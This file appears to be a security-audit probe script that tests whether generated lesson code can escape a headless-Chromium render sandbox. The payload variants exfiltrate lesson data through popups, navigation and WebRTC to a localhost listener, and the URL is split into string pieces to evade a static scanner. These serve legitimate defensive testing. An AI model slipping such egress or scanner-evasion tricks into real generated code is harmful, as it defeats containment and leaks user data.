// B3g probe P1 (NEEDS Chromium: run it where the worker's Chromium is, when the orchestrator says the stack is free).
//
// Question: can generated lesson code make the worker's headless Chromium send a request that `render-check.mjs` neither
// blocks nor reports? `render-check.mjs` blocks with `page.route`, and Playwright's own documentation says page.route does
// not intercept the first request of a popup; `--disable-popup-blocking` is one of Playwright's default switches.
//
// What it does (everything stays on 127.0.0.1 inside the container):
//   1. starts an HTTP listener on a random port of 127.0.0.1 and a UDP listener (for the WebRTC variant);
//   2. checks the payload with the real check.mjs (the static scan must ACCEPT it: that is finding B3g-002);
//   3. runs the real render-check.mjs on a minimal lesson document whose page opens a popup / navigates to the listener;
//   4. prints the render-check report (`ok`, `security`) and every request the listener saw.
// Verdict: "ESCAPE" when the listener saw a hit and the report says ok / has no "Blocked request" for it.
//
// Run (worker container of the audit stack; nothing is copied into the repo):
//   docker compose -f docker-compose.yml -f docker-compose.audit.yml -f docker-compose.audit-mock.yml exec -T worker \
//     node --input-type=module - < docs/audit/2026-11-21/B3g/popup_egress_probe.mjs
// (adjust the -f list to what `make audit-up` prints). Control run: VARIANT=fetch (a fetch built from pieces must be BLOCKED).
import { spawnSync } from "node:child_process";
import dgram from "node:dgram";
import http from "node:http";

const SANDBOX = process.env.SANDBOX_DIR || "/sandbox";
const VARIANT = process.env.VARIANT || "popup"; // popup | navigate | fetch | webrtc
const hits = [];

const web = http.createServer((req, res) => { hits.push(`${req.method} ${req.url} (host ${req.headers.host})`); res.end("ok"); });
await new Promise((r) => web.listen(0, "127.0.0.1", r));
const port = web.address().port;
const udp = dgram.createSocket("udp4");
udp.on("message", (_m, rinfo) => hits.push(`UDP packet from ${rinfo.address}:${rinfo.port}`));
await new Promise((r) => udp.bind(0, "127.0.0.1", r));
const udpPort = udp.address().port;

// The address is assembled from pieces so that check.mjs's one-literal `no-url` rule does not see it.
const U = `const U = ["ht","tp:/","/127.0.0.1:${port}/"].join("");`;
const BODIES = {
  popup: `useEffect(() => { ref.current.ownerDocument.defaultView.open(U + "popup?lesson=" + encodeURIComponent(JSON.stringify(LESSON.pages).slice(0, 40))); }, []);`,
  navigate: `useEffect(() => { ref.current.ownerDocument.location.href = U + "navigate"; }, []);`,
  fetch: `useEffect(() => { ref.current.ownerDocument.defaultView.fetch(U + "fetch"); }, []);`,
  webrtc: `useEffect(() => { const W = ref.current.ownerDocument.defaultView; const pc = new W.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udpPort}" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)); }, []);`,
};
const code = `
function Page_introduction() {
  ${U}
  const ref = useRef(null);
  ${BODIES[VARIANT]}
  return (
    <PageFrame title="Probe">
      <div ref={ref}>This page has more than forty characters of visible text so it is not blank.</div>
    </PageFrame>
  );
}
const PAGES = [{ key: "introduction", title: "Intro", render: Page_introduction }];
function LessonDocument() { return <LessonShell pages={PAGES} />; }
render(<LessonDocument />);
`;
const data = { title: "Probe", pages: { introduction: { title: "Intro", summary: "s", sections: [] } }, media: {} };

const run = (script, payload) => {
  const r = spawnSync("node", [`${SANDBOX}/scripts/${script}`], { cwd: SANDBOX, input: JSON.stringify(payload), encoding: "utf8", timeout: 120000 });
  try { return JSON.parse(r.stdout); } catch { return { raw: r.stdout.slice(0, 300), stderr: r.stderr.slice(-400) }; }
};

const scan = run("check.mjs", { mode: "code", code, required: ["Page_introduction"], components: [], assetIds: [] });
console.log("static scan (check.mjs):", JSON.stringify({ ok: scan.ok, errors: scan.errors }));
const report = run("render-check.mjs", { code, data, pages: ["introduction"], mediaFiles: {}, pageTimeoutMs: 8000 });
await new Promise((r) => setTimeout(r, 1500));
console.log("render-check report:", JSON.stringify(report));
console.log(`listener hits (${VARIANT}):`, JSON.stringify(hits));
const escaped = hits.length > 0 && !(report.security || []).some((s) => s.includes(String(port)));
console.log(escaped ? "ESCAPE: a request left the page and render-check did not report it" : "contained: no unreported request reached the listener");
web.close(); udp.close();
